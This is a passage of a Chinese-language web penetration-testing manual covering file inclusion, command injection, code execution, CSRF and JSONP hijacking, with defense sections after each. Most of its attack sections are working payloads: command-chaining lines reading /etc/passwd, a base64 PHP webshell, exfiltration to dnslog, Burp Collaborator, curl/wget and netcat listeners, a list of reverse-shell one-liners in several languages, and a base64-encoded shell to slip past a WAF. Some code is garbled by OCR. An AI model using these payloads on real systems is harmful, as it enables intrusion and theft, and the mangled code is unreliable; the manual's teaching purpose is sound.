<table><tr><td>符号</td><td>url 编码</td></tr><tr><td>#</td><td>%23</td></tr><tr><td>?</td><td>%3f</td></tr><tr><td>00</td><td>%00</td></tr></table>

以上这个字符都可以截断 

allow_url_fopen $= 0 \mathrm { n }$ 

allow_url_include=On 

http://192.168.0.103/lfi2.php?file=http://192.168.0.103/shell.txt? 

<table><tr><td>System</td><td>Linux moonsec 4.15.0-142-generic #146~16.04.1-Ubuntu SMP Tue Apr 13 09:27:15 UTC 2021 x86_64</td></tr><tr><td>Server API</td><td>Apache 2.0 Handler</td></tr><tr><td>Virtual Directory Support</td><td>disabled</td></tr><tr><td>Configuration File (php.ini) Path</td><td>/etc/php/7.0/apache2</td></tr><tr><td>Loaded Configuration File</td><td>/etc/php/7.0/apache2/php.ini</td></tr><tr><td>Scan this dir for additional .ini files</td><td>/etc/php/7.0/apache2/conf.d</td></tr><tr><td>Additional .ini files parsed</td><td>/etc/php/7.0/apache2/conf.d/10-mysqld.ini, /etc/php/7.0/apache2/conf.d/10-apache.ini, /etc/php/7.0/apache2/conf.d/15-xm1.ini, /etc/php/7.0/apache2/conf.d/20-calendar.ini, /etc/php/7.0/apache2/conf.d/20-cType.ini, /etc/php/7.0/apache2/conf.d/20-curl.ini, /etc/php/7.0/apache2/conf.d/20-dom.ini, /etc/php/7.0/apache2/conf.d/20-exif.ini, /etc/php/7.0/apache2/conf.d/20-fileinfo.ini, /etc/php/7.0/apache2/conf.d/20-ftp.ini, /etc/php/7.0/apache2/conf.d/20-gd.ini, /etc/php/7.0/apache2/conf.d/20-gettext.ini, /etc/php/7.0/apache2/conf.d/20-iconv.ini, /etc.php/7.0/apache2/conf.d/20-json.ini, /etc/php/7.0/apache2/conf.d/20-mbstring.ini, /etc/php/7.0/apache2/conf.d/20-mcrypt.ini, /etc/php/7.0/apache2/conf.d/20-mysqli.ini, /etc/php/7.0/apache2/conf.d/20-pdo_mysqlini, /etc/php/7.0/apache2/conf.d/20-phar.ini, /etc/php/7.0/apache2/conf.d/20-posix.ini, /etc/php/7.0/apache2/conf.d/20-readline.ini, /etc/php/7.0/apache2/conf.d/20-shmop.ini, /etc.php/7.0/apache2/conf.d/20-simplexmlini, /etc/php/7.0/apache2/conf.d/20-sockets.ini, /etc/php/7.0/apache2/conf.d/20-sysvmsgini, /etc/php/7.0/apache2/conf.d/20-sysvsemini, /etc/php/7.0/apache2/conf.d/20-sysvmhini, /etc/php/7.0/apache2/conf.d/20-tokenizerini, /etc/php/7.0/apache2/conf.d/20-wddxini, /etc/php/7.0/apache2/conf.d/20-xm1reader.ini, /etc/php/7.0/apache2/conf.d/20-xslini</td></tr><tr><td>PHP API</td><td>20151012</td></tr><tr><td>PHP Extension</td><td>20151012</td></tr><tr><td>Zend Extension</td><td>320151012</td></tr><tr><td>Zend Extension Build</td><td>API320151012,NTS</td></tr><tr><td>PHP Extension Build</td><td>API20151012,NTS</td></tr></table>

# 4.10. 文件包含漏洞防御方案

1.严格判断包含中的参数是否外部可控，因为文件包含漏洞利用成功与否的关键点就在于被包含的文件是 否可被外部控制； 

2.路径限制：限制被包含的文件只能在某一文件内，一定要禁止目录跳转字符，如："../"； 

3.包含文件验证：验证被包含的文件是否是白名单中的一员； 

4.尽量不要使用动态包含，可以在需要包含的页面固定写好，如：include('head.php')。 

5.设置 allow_url_include 为 Off 

# 5. 命令执行漏洞

# 5.1.1. 命令执行漏洞描述

程序员使用脚本语言(比如 PHP)开发应用程序过程中，脚本语言开发十分快速、简洁，方便，但是也伴随 着一些问题。比如说速度慢，或者无法接触系统底层，如果我们开发的应用,特别是企业级的一些应用需要 去调用一些外部程序。当应用需要调用一些外部程序时就会用到一些执行系统命令的函数。应用在调用这 些函数执行系统命令的时候，如果将用户的输入作为系统命令的参数拼接到命令行中，在没有过滤用户的 输入的情况下，就会造成命令执行漏洞。 

# 相关函数

在 PHP中可以调用外部程序的常见函数： 

system(args) 有回显 

passthru(args)(有回显) 

exec(args) （回显最后一行-必须 echo 输出） 

shell_exec(args) （无回显-必须输出） 

反引号：`` 

popen(handle,mode)(无回显) 

proc_open('cmd','flag','flag')（无回显） 

$process $=$ proc_open('dir',$des,$pipes); 

echo stream_get_contents($pipes[1]); 

# 5.1.2. 命令执行漏洞危害

继承 Web服务器程序的权限，去执行系统命令 

继承 Web 服务器程序的权限，读写文件 

反弹 shell 

控制整个网站 

甚至控制整个服务器 

# 5.1.3. 命令执行漏洞代码分析

从代码中，ipaddress参数是外部可以控制的，经过 explode拆分，再判断类型，再使用 shell_exec函数 调用系统命令，所以存在命令执行漏洞。 

```javascript
SPIKA_ROOT_DIR = "/..//"; include_once SPIKA_ROOT_DIR . 'header.php'; //header("Content-type:text/html; charset=gbk"); \\(result=''; if(isset(\\)_POST['submit']) && \$_POST['ipaddress']! = null){ \\)ip= \\(POST['ipaddress']; // \\)check=explode(\\(.', \\)1p);可以先拆分,然后校验数字以范围,第一位和第四位1-255,中间两位0-255 if(stristrphp_uname('s'), 'windows')); // var dump(php_uname('s')); \\(result.=shell_exec('ping'.\$1p);//直接将变量拼接进来,没做处理 }else { \\)result.=shell_exec('ping -c 4 '.\$1p); } } > <div class="main-content"> 
```

# 5.1.4. 命令执行漏洞攻击

# ;（分号）

命令按照顺序（从左到右）被执行，并且可以用分号进行分隔。当有一条命令执行失败时，不会中断其它 命令的执行。 

ping -c 1 127.0.0.1;whoami 

命令执行漏洞可以直接使用&&或者|和管道命令执行其他命令 

命令链接符号解析 

# | (管道符号)

通过管理符 可以将一个命令的标准输出管理为另外一个命令的标准输入，当它失败后，会执行另外一条命 令 

ping -c 1 127.0.0.1|whoami 

# &(后台任务符号)

命令按照顺序（从左到右）被执行，跟分号作用一样；此符号作用是后台任务符号使 shell在后台执行该 任务，这样用户就可以立即得到一个提示符并继续其他工作 


ping -c 4 127.0.0.1&cat /etc/passwd&


list:x:38:38:Mailing List Manager:/var/list:/usr/sbin/nologin  
ircx:39:39:ircd:/var/run/ircd:/usr/sbin/nologin  
gnats:x:41:41:Gnats Bug-Reporting System (admin)://var/lib/gnats:/usr/sb  
nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin  
systemd-timesync:x:100:102:systemd Time Synchronization,,.,://run/systemd  
systemd-network:x:101:103:systemd Network Management,,.,://run/systemd/ne  
systemd-resolve:x:102:104:systemd Resolver,,.,://run/systemd/resolve:/bin  
systemd-bus-proxy:x:103:105:systemd Bus Proxy,,.,://run/systemd:/bin/fals  
syslog:x:104:108::/home/syslog:/bin/false  
_apt:x:105:65534::/nonexistent:/bin/false  
messagebus:x:106:110::/var/run/dbus:/bin/false  
uuidx:x:107:111::/run/uuidd:/bin/false  
lightdm:x:108:114:Light Display Manager:/var/lib/lightdm:/bin/false  
whoopsie:x:109:117::/nonexistent:/bin/false  
avahi-autoipd:x:110:119:Avahi autoip daemon,,.,://var/lib/avahi-autoipd:/  
avahi:x:111:120:Avahi mDNS daemon,,.,://var/run/avahi-daemon:/bin/false  
dnsmasq:x:112:65534:dnsmasq,,.,://var/lib/misc:/bin/false  
colorx:x:113:123:colour colour management daemon,,.,://var/lib/colord:/bi  
speech-dispatcher:x:114:29:Speech Dispatcher,,.,://var/run/speech-dispatch  
hchipx:x:115:7:HPLIP system user,,.,://var/run/hchip:/bin/false  
kernoops:x:116:65534:Kernel Oops Tracking Daemon,,.,://bin/false  
pulse:x:117:124:PulseAudio daemon,,.,://var/run/pulse:/bin/false  
rtkit:x:118:126:RealtimeKit,,.,://proc:/bin/false  
saned:x:119:127::/var/lib/saned:/bin/false  
usbmux:x:120:46:usbmux daemon,,.,://var/lib/usbmux:/bin/false  
moonsec:x:1000:1000:moonsec,,.,://home/moonsec:/bin/bash  
mysql:x:121:129:MySQL Server,,.,://nonexistent:/bin/false  
sshd:x:122:65534::/var/run/sshd:/usr/sbin/nologin  
postfix:x:123:130::/var/spool/postfix:/bin/false  
fmaster:x:1001:1001::/home/fmaster:/bin/bash  
PING 127.0.0.1 (127.0.0.1) 56(84) bytes of data.  
64 bytes from 127.0.0.1: icmp_seq=1 ttl=64 time=0.012 ms  
64 bytes from 127.0.0.1: icmp_seq=2 ttl=64 time=0.021 ms  
64 bytes from 127.0.0.1: icmp_seq=3 ttl=64 time=0.018 ms  
64 bytes from 127.0.0.1: icmp_seq=4 ttl=64 time=0.021 ms  
--- 127.0.0.1 ping statistics --  
4 packets transmitted, 4 received, $0\%$ packet loss, time 3056ms  
rtt min/avg/max/mdev = 0.012/0.018/0.021/0.003 ms  
^C  
[1] -已完成 ping-c 4 127.0.0.1  
[2] +已完成 cat /etc/passwd 

# &&（逻辑与）

前后的命令的执行存在逻辑与关系，只有【&&】前面的命令执行成功后，它后面的命令才被执行 


ping -c 4 127.0.0.1&&whoami


moonsec@moonsec:/var/www/html/06/vul/rce$ ping -c 4 127.0.0.18&whoami  
PING 127.0.0.1 (127.0.0.1) 56(84) bytes of data.  
64 bytes from 127.0.0.1: icmp_seq=1 ttl=64 time=0.015 ms  
64 bytes from 127.0.0.1: icmp_seq=2 ttl=64 time=0.021 ms  
64 bytes from 127.0.0.1: icmp_seq=3 ttl=64 time=0.021 ms  
64 bytes from 127.0.0.1: icmp_seq=4 ttl=64 time=0.019 ms  
--- 127.0.0.1 ping statistics ---  
4 packets transmitted, 4 received, $0\%$ packet loss, time 3049ms  
rtt min/avg/max/mdev = 0.015/0.019/0.021/0.002 ms  
moonsec 

# ||（逻辑或）

前后命令的执行存在逻辑或关系，只有【||】前面的命令执行失败后，它后面的命令才被执行； 

```txt
ping -c | |whoami 
```

```txt
rft min/avg/max/mdev = 0.015/0.023/0.034/0.006 ms
moonsec@moonsec:/var/www/html/06/vul/rce$ ping -c ||whoami
ping: option requires an argument -- 'c'
Usage: ping [-aAbBdDfhLnOqrRUVV] [-c count] [-i interval] [-I interface]
[-m mark] [-M pmtudisc_option] [-l preload] [-p pattern] [-Q tos]
[-s packetsize] [-S sndbuf] [-t ttl] [-T timestamp_option]
[-w deadline] [-W timeout] [hop1 ...] destination
moonsec 
```

# `（反引号）

当一个命令被解析时，它首先会执行反引号之间的操作。例如执行 echo `ls -a` 将会首先执行 ls并捕获 其输出信息。然后再将它传递给 echo，并将ls的输出结果打印在屏幕上，这被称为命令替换 

```txt
echo `whoami` 
```

# $(command) 命令执行

这是命令替换的不同符号。当反引号被过滤或编码时，可能会更有效。 

```batch
ping -c 4 127.0.0.1 $(whoami) 
```

```txt
[-w deadline] [-W timeout] [hop1 ...] destination  
moonsec@moonsec:/var/www/html/06/vul/rce$ ping -c 4 127.0.0.1 $(whoami)  
PING moonsec (127.0.1.1) 56(124) bytes of data.  
--- moonsec ping statistics ---  
4 packets transmitted, 0 received, 100% packet loss, time 3048ms 
```

# win命令链接符

| & || && 跟 linux 一样 

有回显的 

发现命令执行漏洞，如果是回显的情况下，获取系统敏感信息。 

win操作系统 

```batch
type c:\windows\win.ini 
```

linux 操作系统 

```txt
cat /etc/passwd 
```

无回显 

有回显的情况下相对交少，一般在实战环境环境中，无回显的环境较多，证明漏洞存在就需要各种利用外 通信技巧 

# 5.1.5. 命令执行漏洞外通信技巧

利用管道符号写入 SHELL 

如果存在漏洞的页面有 web服务器，有权限写入，利用 shell命令写入 webshell后门到网站目录，访问即 可获取 webshell 

```txt
echo "PD9waHAgcGhwaW5mbygp02V2YWwo,JF9QT1NUWydjbWQnXSk/Pg==" | base64 -d >shell1. php 
```

```shell
moonsec@moonsec:/var/www/html/06/vul1 \(\S\) : moonsec@moonsec:/var/www/html/06/vul1   
moonsec@moonsec:/var/www/html/06/vul1 echo "PP9wA HagcGhwA5mygpo2VYHwOf9FQTI1NUHydjbWQnXkPg==""|base64 -d >shell.php   
moonsec@moonsec:/var/www/html/06/vul1 cat shell.php   
<?php phpInfo();eval(\\(_POST['cmd'])?>moonsec@moonsec:/var/www/html/06/vul1 
```

带外通信技巧一般都是无回显的情况使用 

dnslog 

dnslog是一个显示解析记录的平台，在无回显的情况下，通过访问 dnslog，dnslog 会把你访问的子域名 的头文件记录下来。 

www.dnslog.cn 

Get SubDomainRefresh Record 

3el05z.dnslog.cn 

<table><tr><td>DNS Query Record</td><td>IP Address</td><td>Created Time</td></tr><tr><td colspan="3">No Data</td></tr></table>

使用反引号`whoami`得到的用户名再，子域名，再使用 icmp协议访问 ping 域名 

ping -c 4 127.0.0.1| ping `whoami`.3el05z.dnslog.cn 

```txt
$ git <moonsec/.vul/www/html/06/vul> moonsec@moonsec:/var/www/html/06/vul$ ping -c 4 127.0.0.1 |ping 'whoami'.3el05z.dnslog.cn
ping: unknown host moonsec.3el05z.dnslog.cn
moonsec@moonsec:/var/www/html/06/vul 
```

如果存在漏洞得情况下 getsubdomin就会得到回显得信息。 

GetSubDomainRefresh Record 

3el05z.dnslog.cn 

<table><tr><td>DNS Query Record</td><td>IP Address</td><td>Created Time</td></tr><tr><td>moonsec.3el05z.dnslog.cn</td><td>219.128.132.90</td><td>2021-06-29 11:53:29</td></tr><tr><td>moonsec.3el05z.dnslog.cn</td><td>219.128.132.90</td><td>2021-06-29 11:53:29</td></tr></table>

# burpsuite burpcollaborator 测试无回显

测试的原理和 dnslog一样 

使用 burpsuite 的 burpcollaborator 复制 

![](image_渗透测试手册WEB安全漏洞/a7d44aa764eb9b287ffe799562fabbf455ea74eb7e2826667e6483d0419fdaf1.jpg)


点击 copyt to clipboard 复制测试的子域名再拼接子域名 

ping -c 4 127.0.0.1| ping `whoami`.xlmiw1sf16svvsbtwr5upgac137tvi.burpcollaborator.net 

![](image_渗透测试手册WEB安全漏洞/57150e1da79d5d640d3133bd5943e8b9acff79e90c7fdd8d2b002895ae49a579.jpg)


Poll now 是刷新频率，如果有访问记录，会自动把请求记录下来，这个时候就能看到回显的字符。 

# 利用日志测试无回显

利用HTTP协议，访问WEB中间件时，iis或者apache或者小型服务，都存在访问日志。在kali上开启python 的小型服务器。再用 curl协议访问远程服务器 ip的 80端口，再到 kali的终端查看记录即可。 

使用 curl 命令 

```txt
ping -c 4 || curl http://192.168.0.133/?^whoami 
```

使用 wget 命令 

```txt
ping -c 4 | |wget http://192.168.0.133/?`whoami 
```

```txt
kali@kali:~/桌面\$ sudo python -m SimpleHTTPServer 80 Serving HTTP on 0.0.0.0 port 80 .. 192.168.0.103 - - [29/Jun/2021 00:25:42] "GET /?moonsec HTTP/1.1" 200 - 
```

netcat 

如果目标系统存在有 netcat 在 ubuntu系统都会存在的。使用命令读取文件传递到远程服务器上 

远程服务器监听命令 

```txt
nc -lp 9999 >passwd 
```

本地执行命令 

```txt
nc 192.168.0.133 9999 </etc/passwd 
```

会在查看远程服务器生成 passwd文件 

```csv
client.vphn
elw-master
impacket-master.zip
password
```
kaliakali:/桌面 $ cat passwd
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/bin/sync
games:x:5:60:games:/usr/sbin/nologin
man:x:6:12:man:/var/cache/man:/usr/sbin/nologin
lp:x:7:7lp:/var/spool/lpd:/usr/sbin/nologin
mail:x:8:8mail:/var/mail:/usr/sbin/nologin
news:x:9:9news:/var/spool/news:/usr/sbin/nologin
uucp:x:10:10uucp:/var/spool/uucp:/usr/sbin/nologin
proxy:x:13:13:proxy:/bin:/usr/sbin/nologin
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
backup:x:34:34:backup:/var/backups:/usr/sbin/nologin
list:x:38:38:Mailing List Manager:/var/list:/usr/sbin/nologin
irc:x:39:39:ircd:/var/run/ircd:/usr/sbin/nologin
gnats:x:41:41:Gnats Bug-Reporting System (admin):/var/lib/gnats:/usr/sbin/nologin
nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin
systemd-timesync:x:100:102/systemd Time Synchronization,,.,/run/systemd:/bin/false
systemd-network:x:101:103/systemd Network Management,,.,/run/systemd/netif:/bin/false
systemd-resolve:x:102:104.systemd Resolver,,.,/run/systemd/resolve:/bin/false
systemd-bus-proxy:x:103:105/systemd Bus Proxy,,.,/run/systemd:/bin/false
syslog:x:104:108::/home/syslog:/bin/false
_apt:x:105:65534::/nonexistent:/bin/false
messagebus:x:106:110::/var/run/dbus:/bin/false
UUID:x:107:111::/run/UUID:/bin/false
lightdm:x:108:114:Light Display Manager:/var/lib/lightdm:/bin/false
whoopsie:x:109:117::/nonexistent:/bin/false
avahi-autoip:d:x:110::Avahi autoip daemon,,.,/var/lib/avahi-autoip:/bin/false
avahi:x:111:120:Avahi mDNS daemon,,.,/var/run/avahi-daemon:/bin/false
dnsmasq:x:112:65534:dnsmsaq,,.,/var/lib/misc:/bin/false
colord:x:113:123,colord colour management daemon,,.,/var/lib/colord:/bin/false
speech-dispatcher:x:114:29:Speech Dispatcher,,.,/var/run/speech-dispatcher:/bin/false
hplip:x:115:7:HPLIP system user,,.,/var/run/hplip:/bin/false
kernoops:x:116:65534:Kernel Oops Tracking Daemon,,.,/bin/false
pulse:x:117:124:PulseAudio daemon,,.,/var/run/pulse:/bin/false
rtkit:x:118:126:RealtimeKit,,.,/proc:/bin/false
saned:x:119:127::/var/run/saned:/bin/false
usbmux:x:120:46;usbmux daemon,,.,/var/run/usbmux:/bin/false
moonsec:x:1000:1000;moonsec,,.,/home/moonsec:/bin/bash
mysql:x:121:129;MySQL Server,.,./nonexistent:/bin/false
ssh:dx:122:65534::/var/run/sshd:/usr/sbin/nologin
postfix:x:123:130::/var/spool/postfix:/bin/false
fmaster:x:1001:1001::/home/fmaster:/bin/bash 
```

# 5.1.6. 命令执行漏洞 nc 反弹 shell

在执行命令漏洞，一般的利用方式是执行反弹 shell，再进行其他的操作。 

执行反弹 shell的命令有许多。 

反弹 shell因为是从受害者，反向连接远程服务器，请求是从内部到外部，所以防火墙防火墙是不会进行 

拦截。 

远程服务器 nc监听命令 

nc -vlnp 8080 

受害者反弹 shell命令，每种语言都有 sock连接命令，可以根据不通过的环境，选择合适的命令。 

bash -i >& /dev/tcp/10.0.0.1/8080 0>&1 

perl -e 'use 

Socket;$i="10.0.0.1"; $\$ 1234$ ;socket(S,PF_INET,SOCK_STREAM,getprotobyname $\binom { \dprime \prime } { \ d t { \mathrm { c p } } } ^ { \dprime \prime } )$ );if(connect( S,sockaddr_in($p,inet_aton($i)))){open(STDIN, $^ { \prime \prime } \mathrm { > } \& \mathrm { > } ^ { \prime \prime } .$ );open(STDOUT, $^ { \prime \prime } \mathrm { > } \& \mathrm { > } ^ { \prime \prime } .$ );open(STDERR, $^ { \prime \prime } \mathrm { > } \& \mathrm { > } ^ { \prime \prime } .$ );ex ec("/bin/sh -i");};' 

python -c 'import 

socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("10.0.0.1 ",1234));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); 

os.dup2(s.fileno(),2); $\mathrm { p } ^ { = }$ subprocess.call(["/bin/sh","-i"]);' 

php -r '$sock=fsockopen("10.0.0.1",1234);exec("/bin/sh -i <&3 >&3 2>&3");' 

ruby -rsocket -e'f=TCPSocket.open("10.0.0.1",1234).to_i;exec sprintf("/bin/sh -i <&%d >&%d 2>&%d",f,f,f)' 

nc -e /bin/sh 10.0.0.1 1234 

rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 10.0.0.1 1234 >/tmp/f 

r = Runtime.getRuntime() 

p = r.exec(["/bin/bash","-c","exec $5 \zeta >$ /dev/tcp/10.0.0.1/2002;cat <&5 | while read line; do \$line 2>&5 >&5; done"] as String[]) 

p.waitFor() 

如果有 waf进行连接，可以把语句进行 base64加密后，因为加密后的字符串没有触发拦截规则，再利用 shell命令再进行解码。 

bash $-  { \mathrm { i } } \phantom { \theta } > \&$ /dev/tcp/192.168.0.103/8080 0>&1 

base64 编码后 YmFzaCAtaSA+JiAvZGV2L3RjcC8xOTIuMTY4LjAuMTAzLzgwODAgMD4mMQ== 

受害者执行 

echo "YmFzaCAtaSA+JiAvZGV2L3RjcC8xOTIuMTY4LjAuMTMzLzgwODAgMD4mMQ $= = ^ { \prime \prime }$ |base64 -d|bash 

远程服务器监听 

![](images/c8c6f72849c811ce234621fd9e774301bff947e963d88d4accf534842a440a62.jpg)


# 5.1.7. 命令执行漏洞防御

不执行外部的应用程序或命令 

尽量使用自定义函数或函数库实现外部应用程序或命令的功能。在执行system、eval等命令执行功能的函 数前，要确认参数内容。 

使用 escapeshellarg 函数处理相关参数 

escapeshellarg函数会将用户引起参数或命令结束的字符进行转义，如单引号“’”会被转义为“’”， 双引号“"”会被转义为“"”，分号“;”会被转义为“;”，这样 escapeshellarg会将参数内容限制在一 对单引号或双引号里面，转义参数中包括的单引号或双引号，使其无法对当前执行进行截断，实现防范命 令注入攻击的目的。 

使用 safe_mode_exec_dir 执行可执行的文件路径 

将 php.ini文件中的 safe_mode设置为 On，然后将允许执行的文件放入一个目录，并使用 

safe_mode_exec_dir指定这个可执行的文件路径。这样，在需要执行相应的外部程序时，程序必须在 safe_mode_exec_dir指定的目录中才会允许执行，否则执行将失败。 

# 6. 代码执行漏洞

# 6.1. 代码执行漏洞描述

当应用在调用一些字符串转化为代码的函数时，没有考虑用户是否能控制这个字符串，将造成代码注入漏 洞(代码执行漏洞)。 

# 6.2. 代码执行常见函数

PHP eval()、assert()、preg_replace() 

python eval 

Java 没有类似于前面两者的函数，但是有反射机制，并且有基于反射机制的表达式引擎，如：0GNL、SpEL、 MVEL 等 

# 6.3. 代码执行漏洞例子

# 6.3.1. 动态代码执行漏洞

动态代码执行漏洞，在程序开发过程中，需要用动态调用函数，如果参数可控的情况下，会造成代码执行 

漏洞。 

```php
<?php
function m_print(){
    echo '这是一个页面';
}
$_GET['a']($_GET['b']);
?> 
```

查看 php 信息 assert 可以执行 php 里面的一些函数比如 phpinfo() 

# 6.3.2. eval 代码执行漏洞

```php
<?php
数据 = asset($_GET['data']);
?>GET['data'];
@eval($_ret = $_data);
echo $_ret;
?>eval — 把字符串作为 PHP 代码执行 
```

# 6.3.3. 正则代码执行漏洞

preg_replace 使用了 /e 模式，导致可以代码执行 

```php
<?php
$data = $_GET['data'];
 preg_replace('/<data>(.*)<\data>/e', '$ret = "\backslash 1"'; $data);
?> 
<form>
    <label>请输入你的数据</label>
    <input type='text' name='data'/>
    <input type='submit' value='提交'/>
</form>
的数据></phpinfo()></data> 
```

# 6.3.4. 代码执行的攻击方法

代码执行漏洞是一种很严重的漏洞，因为能注入执行脚本代码，所以利用的手段很多，常见的执行命令， 获取敏感信息，写入 web后门等 

phpinfo(); 

fputs(fopen("shell.php","a"),"<?php phpinfo();?>"); 

# 6.4. 代码执行的防御方法

1、使用 json 保存数组，当读取时就不需要使用 eval了 

2、对于必须使用 eval的地方，一定严格处理用户数据（白名单、黑名单） 

3、字符串使用单引号包括可控代码，插入前使用 addslashes转义（addslashes、魔数引号、 

htmlspecialchars、 htmlentities、mysql_real_escape_string） 

4、放弃使用 preg_replace 的 e 修饰符，使用 preg_replace_callback()替换（preg_replace_callback()） 

5、若必须使用 preg_replace的 e修饰符，则必用单引号包裹正则匹配出的对象（preg_replace+正则） 

# 7. CSRF 漏洞

# 7.1. csrf 漏洞描述

CSRF 定义： 跨站请求伪造（英语：Cross-site request forgery），也被称为 one-click attack 或者 sessionriding，通常缩写为 CSRF ， 是一种挟制用户在当前已登录的 Web应用程序上执行非本意的操作 的攻击方法。 

简单地说，是攻击者通过一些技术手段欺骗用户的浏览器去访问一个自己曾经认证过的网站并执行一些操 作（如发邮件，发消息，甚至财产操作如转账和购买商品）。由于浏览器曾经认证过，所以被访问的网站 会认为是真正的用户操作而去执行。这利用了 web中用户身份验证的一个漏洞：简单的身份验证只能保证 请求发自某个用户的浏览器，却不能保证请求本身是用户自愿发出的。 

# 7.2. csrf 漏洞攻击原理

用户打开浏览器，访问登陆受信任的 A网站 

在用户信息通过验证后，服务器会返回一个 cookie给浏览器，用户登陆网站A 成功，可以正常发送请求到 网站 A 

用户未退出网站 A，在同一浏览器中，打开一个危险网站 B 

网站 B收到用户请求后，返回一些恶意代码，并发出请求要求访问网站 A 

浏览器收到这些恶意代码以后，在用户不知情的情况下，利用cookie信息，向网站 A发送恶意请求，网站 

A会根据 cookie信息以用户的权限去处理该请求，导致来自网站B 的恶意代码被执行 

![](image_渗透测试手册WEB安全漏洞/f919693e860fd02d79c0a52c6a13e43daeb86ca2ba1c2acbad8ee127489516e4.jpg)


# 7.3. CSRF 漏洞攻击

打开 pichachu靶场来到 csrf（get）漏洞，输入用户登录后发现修改密码处没有任何验证，存在csrf攻 击，通过 csrf漏洞攻击修改资料。 

账号和密码 vinc 123456 

![](image_渗透测试手册WEB安全漏洞/14b6b2445508da6afa6e02dd1175de849c638b962008ef21514918b8c6428bd6.jpg)


![](image_渗透测试手册WEB安全漏洞/8c2d70e982e809cc2e160bf25148012b2bc664307db2bff817b3275e84aa611c.jpg)


使用 burpsuite 构造攻击 exp 输入信息后 选择 generate csrf-poc 

![](image_渗透测试手册WEB安全漏洞/a91c4af6625d640232dc5c9cf33714d4c8386c5f73da994daa254bb2f3ec3a16.jpg)


![](image_渗透测试手册WEB安全漏洞/ee046774ae08c2d9321777d8c45fd78ef776e87ab349b3184754b1bceae17d86.jpg)


复制下来 写入到 poc.html 

# 受害者受到攻击的途径有

1.受害者登录网站后，没有退出的情况下，访问网站 b触发 

2.在存在漏洞的网站，挖掘 xss 漏洞，自动调用这 poc.html 

受害者访问 poc.html 点击 poc.html 

![](image_渗透测试手册WEB安全漏洞/d3a9474321e180b3c6b53a73fb959a32024bd53b10ed3bc5dae7ee17a18130f9.jpg)


# 7.4. CSRF 防御方案

# 1.增加 Token验证（常用做法）

对关键操作增加 Token 参数，token 必须随机，每次都不一样 

# 2关于安全的会话管理（避免会话被利用）

不要在客户端保存敏感信息（比如身份验证信息） 

退出、关闭浏览器时的会话过期机制 

设置会话过机制，比如 15 分钟无操作，则自动登录超时 

# 3访问控制安全管理

敏感信息的修改时需要身份进行二次认证，比如修改账号密码，需要判断旧 密码 

敏感信息的修改使用 POST，而不是GET 

通过 HTTP头部中的 REFERER来限制原页面 

# 4增加验证码

一般在登录（防暴力破解），也可以用在其他重要信息操作的表单中（需要考虑可用性） 

# 8. JSONP 漏洞

# 8.1. JSONP 描述

Jsonp(JSONwithPadding) 是 json的一种"使用模式"，可以让网页从别的域名（网站）那获取资料， 即跨域读取数据。 

为什么我们从不同的域（网站）访问数据需要一个特殊的技术(JSONP)呢？这是因为同源策略，同源策略， 它是由 Netscape 提出的一个著名的安全策略，现在所有支持 JavaScript 的浏览器都会使用这个策略。 

传入 callback值会在结果里面直接返回。因此，如果该参数过滤不严格。可以随便输入：callback值为： alert('1');parseResponse 字符串，返回结果会打印个 alert 窗口，然后也会正常执行。 

攻击者模拟用户向有漏洞的服务器发送 JSONP请求，然后就获取到了用户的某些信息，再将这些信息 发送到攻击者可控的服务。 

# 8.2. JSONP 原理

jSONP的最基本的原理是：动态添加一个<script>标签，而 script标签的 src属性是没有跨域的限制的。 由于同源策略的限制，XmlHttpRequest只允许请求当前源(域名、协议、端口都相同)的资源，如果要进行 跨域请求， 我们可以通过使用 html的 script标记来进行跨域请求，并在响应中返回要执行的 script代 码，其中可以直接使用 JSON传递 javascript对象。 

考虑这样一种情况，存在两个网站 A 和 B，用户在网站 B 上注册并且填写了自己的用户名，手机号，身份 证号等信息，并且网站 B存在一个 jsonp 接口，用户在访问网站 B 的时候。这个 jsonp 接口会返回用户的 

个人信息，并在网站 B 的 html 页面上进行显示。如果网站 B 对此 jsonp 接口的来源验证存在漏洞，那么当 用户访问网站 A 时，网站 A 便可以利用此漏洞进行 JSONP 劫持来获取用户的信息。 

![](image_渗透测试手册WEB安全漏洞/a0b21c41ad54b419f1ad7d1a215e2987222d4ce87f2ad6e7c561cf0d618f333b.jpg)


# 8.3. jsonp 漏洞攻击方法

攻击方法与 csrf类似，都是需要用户登录帐号，身份认证还没有被消除的情况下访问攻击者精心设计好的 的页面。就会获取json数据，把 json数据发送给攻击者。寻找敏感 json数据api 接口，构造恶意的代码。 发送给用户，用户访问有恶意的页面，数据会被劫持发送到远程服务器。 

# 8.4. jsonp 漏洞攻击案例

访问 json.html会得到账号和手机号码等敏感信息。 

![](image_渗透测试手册WEB安全漏洞/8e7c7a91cf9d54976174e0de8691a1870cd9b271555012f0925e5c48e95d180c.jpg)


user.php是json文件，存在用户的敏感信息。 

![](image_渗透测试手册WEB安全漏洞/4ae9e61be4f3d981bf2fdfafe37d489168c2d3880d9021720c8549ba74bf4648.jpg)


看到页面是没有任何防御，可以直接获取的。 

分析代码 user.php 设置头响应是 json 文件，存在可控参数 callback 

ileEdit Selection Find View Goto Iools Project Preferences Help 

![](image_渗透测试手册WEB安全漏洞/5e662d96c06a589999a6e32f16c56947108ad730f7ebef2e923043acb2f7ff87.jpg)


访问 json.html callback 设置为 jsonp2 会调用 jsonp2 函数 会弹窗用户信息。 

```html
<!DOCTYPE html> <html lang="en"> <head> <meta charset="UTF-8"> <title>jsonp劫持</title> <script src="http://apps.bdimg.com/libs/jquery/1.10.2/jquery.min.js"></script> </head> <body> <script function jsonp2(data){alert(JSON_stringify(data));}</script> <script src="http://www.exp01.com/user.php?callback=jsonp2"></script> </body> </html> 
```

# 8.5. 构造 jsonp 攻击代码

远程文件写入代码 

```php
<?php
if ($GET['file']) {
    file_put Contents('json.txt', $_GET['file']);
}
?>  
jsonp劫持代码  
<!DOCTYPE html>  
<html>
<head>
<meta charset="UTF-8">
<title></title>
<script src="http://apps.bdimg.com/libz/jquery/1.10.2/jquery.min.js"></script>
<script>
function test(data) {
